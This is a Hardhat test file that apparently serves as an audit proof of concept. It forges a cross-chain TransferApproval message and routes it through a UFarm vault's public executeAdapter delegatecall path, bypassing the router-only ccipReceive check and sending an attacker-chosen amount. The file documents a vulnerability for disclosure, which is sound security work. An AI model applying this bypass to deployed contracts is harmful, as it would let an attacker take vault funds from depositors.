import { expect } from "chai";
import { network } from "hardhat";
import { deployConfiguredCore } from "../helpers/deploy-core";
import { CROSS_CHAIN_ADAPTER_ID } from "./helpers";
import { configureValueToken } from "../helpers/value-token";

const { ethers } = await network.create();

const CORE_CURATOR_REGISTRAR = 1n << 0n;
const CORE_CONFIG_MANAGER = 1n << 1n;
const CORE_ADAPTER_MANAGER = 1n << 3n;
const VAULT_ASSET_MANAGER = 1n << 0n;

const SessionState = {
  Idle: 0n,
  ApprovalRequested: 1n,
  TransferDispatched: 2n,
  AwaitingSatelliteCompletion: 3n,
};

const MessageType = {
  TransferRequest: 0n,
  TransferApproval: 1n,
  TransferSent: 2n,
  TransferReceipt: 3n,
  Reset: 4n,
};

function encodeCrossChainMessage(
  messageType: bigint,
  sourceChainId: bigint,
  destinationChainId: bigint,
  sessionNonce: bigint,
  amount: bigint,
) {
  return ethers.AbiCoder.defaultAbiCoder().encode(
    ["uint16", "uint8", "uint64", "uint64", "uint64", "uint256"],
    [1n, messageType, sourceChainId, destinationChainId, sessionNonce, amount],
  );
}

function decodeRouterPayload(raw: string) {
  const abi = ethers.AbiCoder.defaultAbiCoder();
  const [version, messageType, sourceChainId, destinationChainId, sessionNonce, amount] = abi.decode(
    ["uint16", "uint8", "uint64", "uint64", "uint64", "uint256"],
    raw,
  );
  return { version, messageType, sourceChainId, destinationChainId, sessionNonce, amount };
}

async function deployFixture(accountingChainId = 1n) {
  const [authority, registrar, curatorOwner, vaultOwner, assetManager] = await ethers.getSigners();
  const { core } = await deployConfiguredCore(ethers, authority, { accountingChainId });
  const router = await ethers.deployContract("MockCCIPRouter");
  const feeToken = await ethers.deployContract("MockERC20", ["Fee Token", "FEE", 18]);
  const asset = await ethers.deployContract("MockERC20", ["USD Coin", "USDC", 18]);
  const adapter = await ethers.deployContract("CrossChainAdapter");

  await core.setPermissionMask(
    registrar.address,
    (1n << 253n) | CORE_CURATOR_REGISTRAR | CORE_CONFIG_MANAGER | CORE_ADAPTER_MANAGER,
  );
  await configureValueToken(ethers, core.connect(registrar), asset);

  const curatorTx = await core.connect(registrar).createCurator(curatorOwner.address, ethers.id("cc-bypass-curator"));
  const curatorReceipt = await curatorTx.wait();
  const curatorEvent = curatorReceipt?.logs
    .map((log) => {
      try {
        return core.interface.parseLog(log);
      } catch {
        return null;
      }
    })
    .find((parsed) => parsed?.name === "CuratorCreated");
  const curator = await ethers.getContractAt("UFarmCurator", curatorEvent!.args.curator as string);

  const vaultTx = await curator
    .connect(curatorOwner)
    .createVault(
      ethers.id("cc-bypass-vault"),
      vaultOwner.address,
      "UFarm Cross-Chain Vault",
      "uXCC",
      await asset.getAddress(),
    );
  const vaultReceipt = await vaultTx.wait();
  const vaultEvent = vaultReceipt?.logs
    .map((log) => {
      try {
        return curator.interface.parseLog(log);
      } catch {
        return null;
      }
    })
    .find((parsed) => parsed?.name === "VaultCreated");
  const vault = await ethers.getContractAt("UFarmVault", vaultEvent!.args.vault as string);

  await vault.connect(vaultOwner).setPermissionMask(assetManager.address, (1n << 253n) | VAULT_ASSET_MANAGER);
  await core.connect(registrar).setVaultAdapter(CROSS_CHAIN_ADAPTER_ID, ethers.ZeroAddress, await adapter.getAddress());
  await feeToken.mint(await vault.getAddress(), 1_000_000n);

  return { authority, registrar, curator, core, router, feeToken, asset, adapter, vault, assetManager, vaultOwner };
}

describe("CCIP receive authorization bypass via executeAdapter", function () {
  it("VAULT_ASSET_MANAGER forges an accounting-chain TransferApproval without going through the CCIP router", async function () {
    const fixture = await deployFixture(1n);
    const { core, registrar, router, feeToken, asset, adapter, vault, assetManager } = fixture;
    const localChainId = (await ethers.provider.getNetwork()).chainId;
    const accountingChainId = 1n;
    const destinationChainId = 42_161n;

    await core.connect(registrar).setCCIPSelector(accountingChainId, 8_001n);
    await core.connect(registrar).setCCIPSelector(destinationChainId, 9_001n);
    await core.connect(registrar).setCrossChainRouter(await router.getAddress());
    await core.connect(registrar).setCrossChainFeeToken(await feeToken.getAddress());
    await core.connect(registrar).setCrossChainToken(await asset.getAddress());
    await core.connect(registrar).setCrossChainGasLimit(500_000n);
    await router.setFee(1n);

    // 1. Start a legitimate outbound session: state -> ApprovalRequested, sessionNonce = 1.
    //    The accounting chain has NOT approved anything (no CCIP message was delivered by the router).
    await vault
      .connect(assetManager)
      .executeAdapter(
        CROSS_CHAIN_ADAPTER_ID,
        adapter.interface.encodeFunctionData("crossChainTransfer", [destinationChainId, 777n]),
      );
    expect((await vault.crossChainState()).state).to.equal(SessionState.ApprovalRequested);

    // 2. Build the TransferApproval the accounting chain would send.
    //    sourceChainSelector = selector configured for accountingChainId (public config, readable).
    //    sessionNonce = 1, amount = 999 (attacker-chosen, NOT the requested 777).
    const message = {
      messageId: ethers.keccak256(ethers.toUtf8Bytes("forged-approval")),
      sourceChainSelector: 8_001n,
      sender: ethers.AbiCoder.defaultAbiCoder().encode(["address"], [await vault.getAddress()]),
      data: encodeCrossChainMessage(MessageType.TransferApproval, localChainId, destinationChainId, 1n, 999n),
      destTokenAmounts: [],
    };

    // 3. The vault's own ccipReceive guard correctly rejects non-router callers.
    await expect(vault.connect(assetManager).ccipReceive(message)).to.be.revertedWithCustomError(vault, "Unauthorized");

    // 4. Bypass: route the exact same CCIP message through the public executeAdapter ->
    //    CrossChainAdapter.onCCIPReceive delegatecall path. The router-only check is skipped.
    await vault
      .connect(assetManager)
      .executeAdapter(CROSS_CHAIN_ADAPTER_ID, adapter.interface.encodeFunctionData("onCCIPReceive", [message]));

    // 5. The vault accepted the forged approval: session cleared and a TransferSent carrying the
    //    attacker-chosen amount 999 (not the requested 777) was dispatched to the destination chain.
    expect((await vault.crossChainState()).state).to.equal(SessionState.Idle);
    expect(await router.lastTokenAmountCount()).to.equal(1n);
    expect(await router.lastTokenAmount(0)).to.deep.equal([await asset.getAddress(), 999n]);
    const payload = decodeRouterPayload(await router.lastData());
    expect(payload.messageType).to.equal(MessageType.TransferSent);
    expect(payload.destinationChainId).to.equal(destinationChainId);
    expect(payload.amount).to.equal(999n);
    expect(await vault.settlementAllowedAt()).to.not.equal(ethers.MaxUint256);

    console.log("FORGED APPROVAL ACCEPTED WITHOUT ROUTER:", {
      state: (await vault.crossChainState()).state.toString(),
      tokenAmountSent: (await router.lastTokenAmount(0)).map((x: any) => x.toString()),
      messageType: payload.messageType.toString(),
      amount: payload.amount.toString(),
    });
  });
});
